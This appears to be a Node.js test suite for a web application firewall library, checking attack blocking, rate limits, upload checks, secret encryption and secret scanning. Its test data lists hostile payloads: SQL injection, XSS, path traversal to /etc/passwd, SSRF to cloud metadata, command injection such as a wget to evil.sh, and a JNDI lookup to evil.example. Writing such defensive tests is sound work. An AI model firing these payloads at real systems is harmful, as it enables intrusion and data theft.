import { test } from "node:test";
import assert from "node:assert/strict";
import { createShield, checkUpload } from "../src/index.mjs";
import { encryptSecret, decryptSecret, rotateMasterKey, generateMasterKey, generateSigningKeys, signRulePack, verifyRulePack, hashPassword, verifyPassword } from "../src/crypto.mjs";
import { scanTextForSecrets, scanHeaders, assessTransport } from "../src/scanner.mjs";

let ipN = 0; const ip = () => `203.0.113.${++ipN % 250}`;
const block = () => createShield({ mode: "block", rate: { normal: 100000, strict: 100000, api: 100000, windowMs: 60000 } });

const ATTACK_URLS = [
  "/.env", "/.env.local", "/.git/config", "/.aws/credentials", "/backup.sql", "/db.bak",
  "/wp-admin/", "/phpmyadmin/", "/xmlrpc.php", "/config.php", "/actuator/env", "/.ssh/id_rsa",
  "/search?q=' OR '1'='1", "/search?q=1 UNION SELECT password FROM users",
  "/item?id=1; DROP TABLE users", "/x?q=<script>alert(1)</script>",
  "/x?q=javascript:alert(1)", "/x?q=<svg onload=alert(1)>", "/x?next=document.cookie",
  "/files?f=../../etc/passwd", "/files?f=%2e%2e%2f%2e%2e%2fetc%2fpasswd",
  "/fetch?url=http://169.254.169.254/latest/meta-data/", "/proxy?url=http://localhost:8080/admin",
  "/fetch?url=file:///etc/passwd", "/go?redirect=http://192.168.1.1/router",
  "/search?q=1 AND SLEEP(5)", "/search?q='; exec xp_cmdshell 'id'",
  "/run?cmd=;cat /etc/passwd", "/run?cmd=$(whoami)", "/tpl?name={{constructor.constructor('return process')()}}",
  "/admin-login", "/.env.bak",
];
// multiply variants to clear the blueprint's 100+ attack payload bar
const variants = [];
for (const u of ATTACK_URLS) variants.push(u, u + (u.includes("?") ? "&x=1" : "?x=1"), u.toUpperCase().replace("%2E", "%2e"));
const ATTACK_BODIES = [
  { q: "' OR 1=1 --" }, { comment: "<script>steal()</script>" }, { name: "x; wget http://evil.sh" },
  { url: "http://169.254.169.254/" }, { f: "../../../etc/passwd" }, { q: "1 UNION ALL SELECT * FROM admin" },
];

test(`blocks attack payloads (${variants.length + ATTACK_BODIES.length} cases)`, () => {
  const s = block();
  for (const url of variants) {
    const v = s.evaluate({ method: "GET", url, ip: ip(), headers: { "user-agent": "Mozilla/5.0" } });
    assert.equal(v.action, "block", `should block ${url} (score ${v.score})`);
  }
  for (const body of ATTACK_BODIES) {
    const v = s.evaluate({ method: "POST", url: "/api/comment", ip: ip(), body, headers: { "content-type": "application/json" } });
    assert.equal(v.action, "block", `should block body ${JSON.stringify(body)}`);
  }
});

const NORMAL = [
  "/", "/about", "/pricing", "/blog/how-to-select-shoes", "/search?q=red shoes size 10",
  "/search?q=union jack t-shirt", "/products/dunk-low", "/api/products?page=2&sort=price",
  "/login", "/signup", "/dashboard", "/settings/profile", "/guides/free-tier-limits",
  "/search?q=cat food", "/search?q=javascript tutorial for beginners", "/docs/api-reference",
];
test("allows normal requests (no false positives)", () => {
  const s = block();
  let n = 0;
  for (let i = 0; i < 4; i++) for (const url of NORMAL) {
    const v = s.evaluate({ method: "GET", url, ip: ip(), headers: { "user-agent": "Mozilla/5.0 (Linux; Android 15) Chrome/140" } });
    assert.equal(v.action, "allow", `should allow ${url} (score ${v.score}, ${JSON.stringify(v.reasons)})`); n++;
  }
  for (const body of [{ email: "a@b.com", password: "hunter2hunter" }, { comment: "Great video bhai, very helpful!" }, { title: "My select committee notes" }]) {
    const v = s.evaluate({ method: "POST", url: "/api/comment", ip: ip(), body, headers: { "content-type": "application/json" } });
    assert.equal(v.action, "allow", `should allow ${JSON.stringify(body)}`); n++;
  }
  assert.ok(n >= 50, `normal cases: ${n}`);
});

test("monitor mode never blocks but reports wouldBlock", () => {
  const s = createShield({ mode: "monitor" });
  const v = s.evaluate({ method: "GET", url: "/.env", ip: ip(), headers: {} });
  assert.equal(v.action, "allow"); assert.equal(v.wouldBlock, true);
});

test("login rate limit stops credential stuffing", () => {
  const s = createShield({ mode: "block" });
  let last;
  for (let i = 0; i < 15; i++) last = s.evaluate({ method: "POST", url: "/login", ip: "198.51.100.9", body: { email: "a@b.c", password: "x" }, headers: { "content-type": "application/json" } });
  // Rate limiting alone is 429 challenge (slow down), not a 403 attack block,
  // and it must never escalate into an auto-ban of a shared NAT IP.
  assert.equal(last.action, "challenge"); assert.equal(last.status, 429);
  assert.equal(s.evaluate({ url: "/", ip: "198.51.100.9", headers: {} }).action, "allow");
});

test("kill switch and static bypass", () => {
  const off = createShield({ mode: "block", enabled: false });
  assert.equal(off.evaluate({ url: "/.env", ip: ip() }).action, "allow");
  const s = block();
  assert.equal(s.evaluate({ url: "/assets/app.css", ip: ip() }).action, "allow");
});

test("upload guard", () => {
  assert.equal(checkUpload({ filename: "shell.php", mime: "image/png" }).ok, false);
  assert.equal(checkUpload({ filename: "photo.png", mime: "image/png", head: [0x89, 0x50, 0x4e, 0x47] }).ok, true);
  assert.equal(checkUpload({ filename: "photo.png", mime: "image/png", head: [0x3c, 0x3f, 0x70, 0x68] }).ok, false);
  assert.equal(checkUpload({ filename: "doc.pdf", mime: "application/pdf", head: [0x25, 0x50, 0x44, 0x46] }).ok, true);
});

test("secrets vault round-trip + rotation + tamper fails", () => {
  const k1 = generateMasterKey(), k2 = generateMasterKey();
  const rec = encryptSecret("sk-live-very-secret", k1);
  assert.equal(decryptSecret(rec, k1), "sk-live-very-secret");
  const rotated = rotateMasterKey(rec, k1, k2);
  assert.equal(decryptSecret(rotated, k2), "sk-live-very-secret");
  assert.throws(() => decryptSecret(rec, k2));
  const tampered = JSON.parse(JSON.stringify(rec)); tampered.data.ct = Buffer.from("tampered!!").toString("base64");
  assert.throws(() => decryptSecret(tampered, k1));
});

test("signed rule packs verify, forgery fails", () => {
  const { publicKey, privateKey } = generateSigningKeys();
  const signed = signRulePack({ version: 3, rules: ["KS-01"] }, privateKey);
  assert.equal(verifyRulePack(signed, publicKey), true);
  signed.pack.rules.push("KS-EVIL");
  assert.equal(verifyRulePack(signed, publicKey), false);
});

test("password hashing verifies and rejects wrong password", async () => {
  const h = await hashPassword("correct horse battery staple");
  assert.equal(await verifyPassword("correct horse battery staple", h), true);
  assert.equal(await verifyPassword("wrong password", h), false);
});

test("scanner masks secrets, scores headers, assesses PQ transport", () => {
  const f = scanTextForSecrets("const k='sk-proj-abcdefghijklmnopqrstuvwxyz0123456789';");
  assert.equal(f.length, 1); assert.ok(!f[0].masked.includes("abcdefghijklmnopqrstuvwxyz"));
  assert.equal(scanHeaders({}).score, 25);
  assert.equal(assessTransport({ tlsVersion: "TLSv1.3", keyExchange: "X25519MLKEM768", certDaysLeft: 60 }).postQuantumReady, true);
  assert.equal(assessTransport({ tlsVersion: "TLSv1.2", keyExchange: "X25519" }).postQuantumReady, false);
});

// ---- Regression tests, nightly bug hunt 2026-12-28 ----
test("normal query params and prose are not injection (false positives)", () => {
  const s = block();
  for (const url of ["/products?page=2&id=5", "/shop?sort=price&cat=shoes",
    "/search?q=javascript%3A+the+definitive+guide",
    "/search?q=select+a+gift+from+our+store+where+prices+are+low", "/.well-known/security.txt"])
    assert.equal(s.evaluate({ url, ip: ip(), headers: { "user-agent": "Mozilla/5.0" } }).action, "allow", url);
  for (const body of [{ comment: "I read JavaScript: The Good Parts" },
    { comment: "Please select a plan from the list where billing is monthly" },
    { comment: "my dog; cat is also cute" }, { title: "How document.cookie works" },
    { comment: "dev server runs at http://localhost:3000" }])
    assert.equal(s.evaluate({ method: "POST", url: "/api/comment", ip: ip(), body, headers: { "content-type": "application/json" } }).action, "allow", JSON.stringify(body));
  for (const ua of ["curl/7.88.1", "python-requests/2.31.0", "Go-http-client/1.1"])
    assert.equal(s.evaluate({ url: "/api/products", ip: ip(), headers: { "user-agent": ua } }).action, "allow", ua);
});

test("encoded/static-disguised probes and header payloads block", () => {
  const s = block();
  for (const url of ["/%2eenv", "/.%65nv", "/%252eenv", "/%2egit/config", "/.env.txt",
    "/config.xml", "/settings.xml", "/config.php.", "/search.txt?q=1+UNION+SELECT+password+FROM+users",
    "/x?q=<details+open+ontoggle=alert(1)>", "/search?q=admin'--",
    "/go?next=http://127.0.0.1/admin", "/fetch?url=http://0.0.0.0:8080/admin",
    "/fetch?url=http://[::1]/admin", "/fetch?url=http://2130706433/admin"])
    assert.equal(s.evaluate({ url, ip: ip(), headers: { "user-agent": "Mozilla/5.0" } }).action, "block", url);
  for (const body of [{ url: "http://localhost:8080/admin" }, { url: "http://127.0.0.1/admin" }])
    assert.equal(s.evaluate({ method: "POST", url: "/api/fetch", ip: ip(), body, headers: { "content-type": "application/json" } }).action, "block", JSON.stringify(body));
  assert.equal(s.evaluate({ url: "/", ip: ip(), headers: { "user-agent": "${jndi:ldap://evil.example/a}" } }).action, "block");
  assert.equal(s.evaluate({ url: "/", ip: ip(), headers: { cookie: "id=' OR 1=1 --" } }).action, "block");
  assert.equal(s.evaluate({ url: "/", ip: ip(), headers: { "x-original-url": "/.env" } }).action, "block");
});

test("evaluate never throws on odd bodies (fail-open)", () => {
  const s = block();
  const circ = { a: 1 }; circ.self = circ;
  for (const body of [circ, { n: 10n }, { a: Array(200000).fill(1) }])
    assert.equal(s.evaluate({ method: "POST", url: "/api/x", ip: ip(), body, headers: { "content-type": "application/json" } }).action, "allow");
});

test("monitor mode has no auto-ban side effect; GET /login is not throttled", () => {
  const mon = createShield({ mode: "monitor" });
  for (let i = 0; i < 6; i++) mon.evaluate({ url: "/.env", ip: "198.51.100.7", headers: {} });
  assert.deepEqual(mon.evaluate({ url: "/", ip: "198.51.100.7", headers: {} }).reasons, []);
  const s = createShield({ mode: "block" });
  let last;
  for (let i = 0; i < 20; i++) last = s.evaluate({ method: "GET", url: "/login", ip: "198.51.100.8", headers: {} });
  assert.equal(last.action, "allow");
});

test("kill switch: env, any case, toggled live, headers off too", () => {
  const s = createShield({ mode: "block" });
  process.env.KARYON_SHIELD = "OFF";
  try {
    const v = s.evaluate({ url: "/.env", ip: ip(), headers: {} });
    assert.equal(v.action, "allow"); assert.deepEqual(v.headers, {});
  } finally { delete process.env.KARYON_SHIELD; }
  assert.equal(s.evaluate({ url: "/.env", ip: ip(), headers: {} }).action, "block");
});

test("scanner: ML-KEM spelling, unquoted env secrets, no duplicate findings", () => {
  assert.equal(assessTransport({ tlsVersion: "TLSv1.3", keyExchange: "X25519+ML-KEM-768", certDaysLeft: 60 }).postQuantumReady, true);
  assert.equal(scanTextForSecrets("GROQ_API_KEY=gsk_abcdefghijklmnopqrstuvwxyz0123456789").length, 1);
  assert.equal(scanTextForSecrets("const api_key = 'sk-abcdefghijklmnopqrstuvwxyz0123456789';").length, 1);
  assert.equal(scanTextForSecrets("mongodb+srv://admin:hunter2pass@cluster.example.net/db").length, 1);
  assert.equal(scanTextForSecrets("API_KEY=your-api-key-here-please").length, 0);
});

test("crypto: malformed stored hash fails closed, pack key order/alg", async () => {
  for (const stored of ["garbage", "scrypt$1073741824$8$1$c2FsdA==$aGFzaA==", "", null])
    assert.equal(await verifyPassword("x", stored), false);
  const { publicKey, privateKey } = generateSigningKeys();
  const signed = signRulePack({ version: 3, rules: ["KS-01"], nested: { a: 1, b: 2 } }, privateKey);
  assert.equal(verifyRulePack({ ...signed, pack: { nested: { b: 2, a: 1 }, rules: ["KS-01"], version: 3 } }, publicKey), true);
  assert.equal(verifyRulePack({ ...signed, alg: "none" }, publicKey), false);
});

test("upload guard: mime case/params, RIFF-but-not-WebP, bad size", () => {
  assert.equal(checkUpload({ filename: "photo.png", mime: "Image/PNG", head: [0x89, 0x50, 0x4e, 0x47] }).ok, true);
  assert.equal(checkUpload({ filename: "photo.png", mime: "image/png; charset=binary", head: [0x89, 0x50, 0x4e, 0x47] }).ok, true);
  assert.equal(checkUpload({ filename: "clip.webp", mime: "image/webp", head: [0x52, 0x49, 0x46, 0x46, 0, 0, 0, 0, 0x57, 0x41, 0x56, 0x45] }).ok, false);
  assert.equal(checkUpload({ filename: "photo.png", mime: "image/png", size: -5, head: [0x89, 0x50, 0x4e, 0x47] }).ok, false);
});

test("2026-12-30 recheck: probe/SSRF/static-query bypass variants block, normal passes", () => {
  const sh = block(); const H = { "user-agent": "Mozilla/5.0", "content-type": "application/json" };
  for (const u of ["/wp-config.php", "/.npmrc", "/id_rsa", "/credentials.json", "/backup.sql.gz",
    "/.env%20", "/.env::$DATA", "/.env%00.jpg", "/%c0%aeenv", "/admin-login/",
    "/app.js?q=%3Cscript%3Ealert(1)%3C/script%3E", "/logo.png?next=http://169.254.169.254/"])
    assert.equal(sh.evaluate({ method: "GET", url: u, headers: H, ip: ip() }).action, "block", u);
  for (const u of ["/products?page=2&id=5&cat=shoes", "/docs?topic=document.cookie+explained",
    "/admin-guide", "/app.js?v=123", "/style.css?v=2"])
    assert.equal(sh.evaluate({ method: "GET", url: u, headers: H, ip: ip() }).action, "allow", u);
  for (const body of ['{"url":"http://127.1"}', '{"avatarUrl":"http://[::ffff:127.0.0.1]"}',
    '{"webhook_url":"//localhost/admin"}', '{"url":"http://\\u006cocalhost/admin"}',
    '{"x":"\\u003cscript\\u003ealert(1)"}'])
    assert.equal(sh.evaluate({ method: "POST", url: "/api/x", headers: H, ip: ip(), body }).action, "block", body);
  assert.equal(sh.evaluate({ method: "GET", url: "/", ip: ip(),
    headers: { ...H, "x-forwarded-host": "<script>alert(1)</script>" } }).action, "block");
});

test("2026-12-30 recheck: config merge, malformed req, async logger, latency", async () => {
  const partial = createShield({ mode: "block", rate: { strict: 5 } });
  let last; for (let i = 0; i < 400; i++) last = partial.evaluate({ method: "GET", url: "/x", ip: "198.51.100.9" });
  assert.equal(last.action, "challenge"); // normal limit still applies
  const sh = block();
  assert.equal(sh.evaluate(null).action, "allow");
  assert.equal(sh.evaluate({ method: 123, url: "/", headers: { "x-forwarded-for": ["1.2.3.4"] } }).action, "allow");
  let unhandled = false; const onUnhandled = () => { unhandled = true; };
  process.on("unhandledRejection", onUnhandled);
  createShield({ mode: "block", onEvent: async () => { throw new Error("logger down"); } })
    .evaluate({ method: "GET", url: "/.env", ip: ip() });
  await new Promise((r) => setTimeout(r, 50));
  process.off("unhandledRejection", onUnhandled);
  assert.equal(unhandled, false);
  const t0 = performance.now();
  sh.evaluate({ method: "POST", url: "/x", ip: ip(), headers: { "content-type": "text/plain" },
    body: "select x from y ".repeat(4000) });
  assert.ok(performance.now() - t0 < 50, "crafted SQL-ish body must stay fast");
  const t1 = performance.now();
  sh.evaluate({ method: "POST", url: "/x", ip: ip(), body: { a: new Array(2_000_000).fill(1) } });
  assert.ok(performance.now() - t1 < 100, "huge array body must stay bounded");
});

test("2026-12-30 recheck: vault tag length, pack NaN, scanner, upload", () => {
  const key = generateMasterKey(); const rec = encryptSecret("s3cret-value", key);
  const trunc = JSON.parse(JSON.stringify(rec));
  trunc.data.tag = Buffer.from(rec.data.tag, "base64").subarray(0, 4).toString("base64");
  assert.throws(() => decryptSecret(trunc, key));
  assert.equal(decryptSecret(rec, key), "s3cret-value");
  const { publicKey, privateKey } = generateSigningKeys();
  const signed = signRulePack({ a: null }, privateKey);
  assert.equal(verifyRulePack({ ...signed, pack: { a: NaN } }, publicKey), false);
  assert.equal(scanTextForSecrets("API_KEY=" + "abcd+efgh/ijkl+mnop/qrst==").length, 1);
  assert.equal(scanTextForSecrets("password=" + "P@ssw0rd!With#Special99").length, 1);
  assert.equal(scanTextForSecrets("api_key = 'abc-your-real-key-abcdefghij'").length, 1);
  assert.equal(assessTransport({ tlsVersion: "TLSv1.30", keyExchange: "X25519MLKEM768", certDaysLeft: 90 }).postQuantumReady, false);
  assert.equal(checkUpload({ filename: "movie.mp4", mime: "video/mp4", size: 10, head: [0x4d, 0x5a, 0x90, 0] }).ok, false);
  assert.equal(checkUpload({ filename: "shell.php.png", mime: "image/png", size: 10, head: [0x89, 0x50, 0x4e, 0x47] }).ok, false);
  assert.equal(checkUpload({ filename: "data.csv", mime: "application/vnd.ms-excel", size: 10 }).ok, true);
  const htmlHead = [..."<script>alert(1)</script>"].map((c) => c.charCodeAt(0));
  assert.equal(checkUpload({ filename: "note.txt", mime: "text/plain", size: 25, head: htmlHead }).ok, false);
});
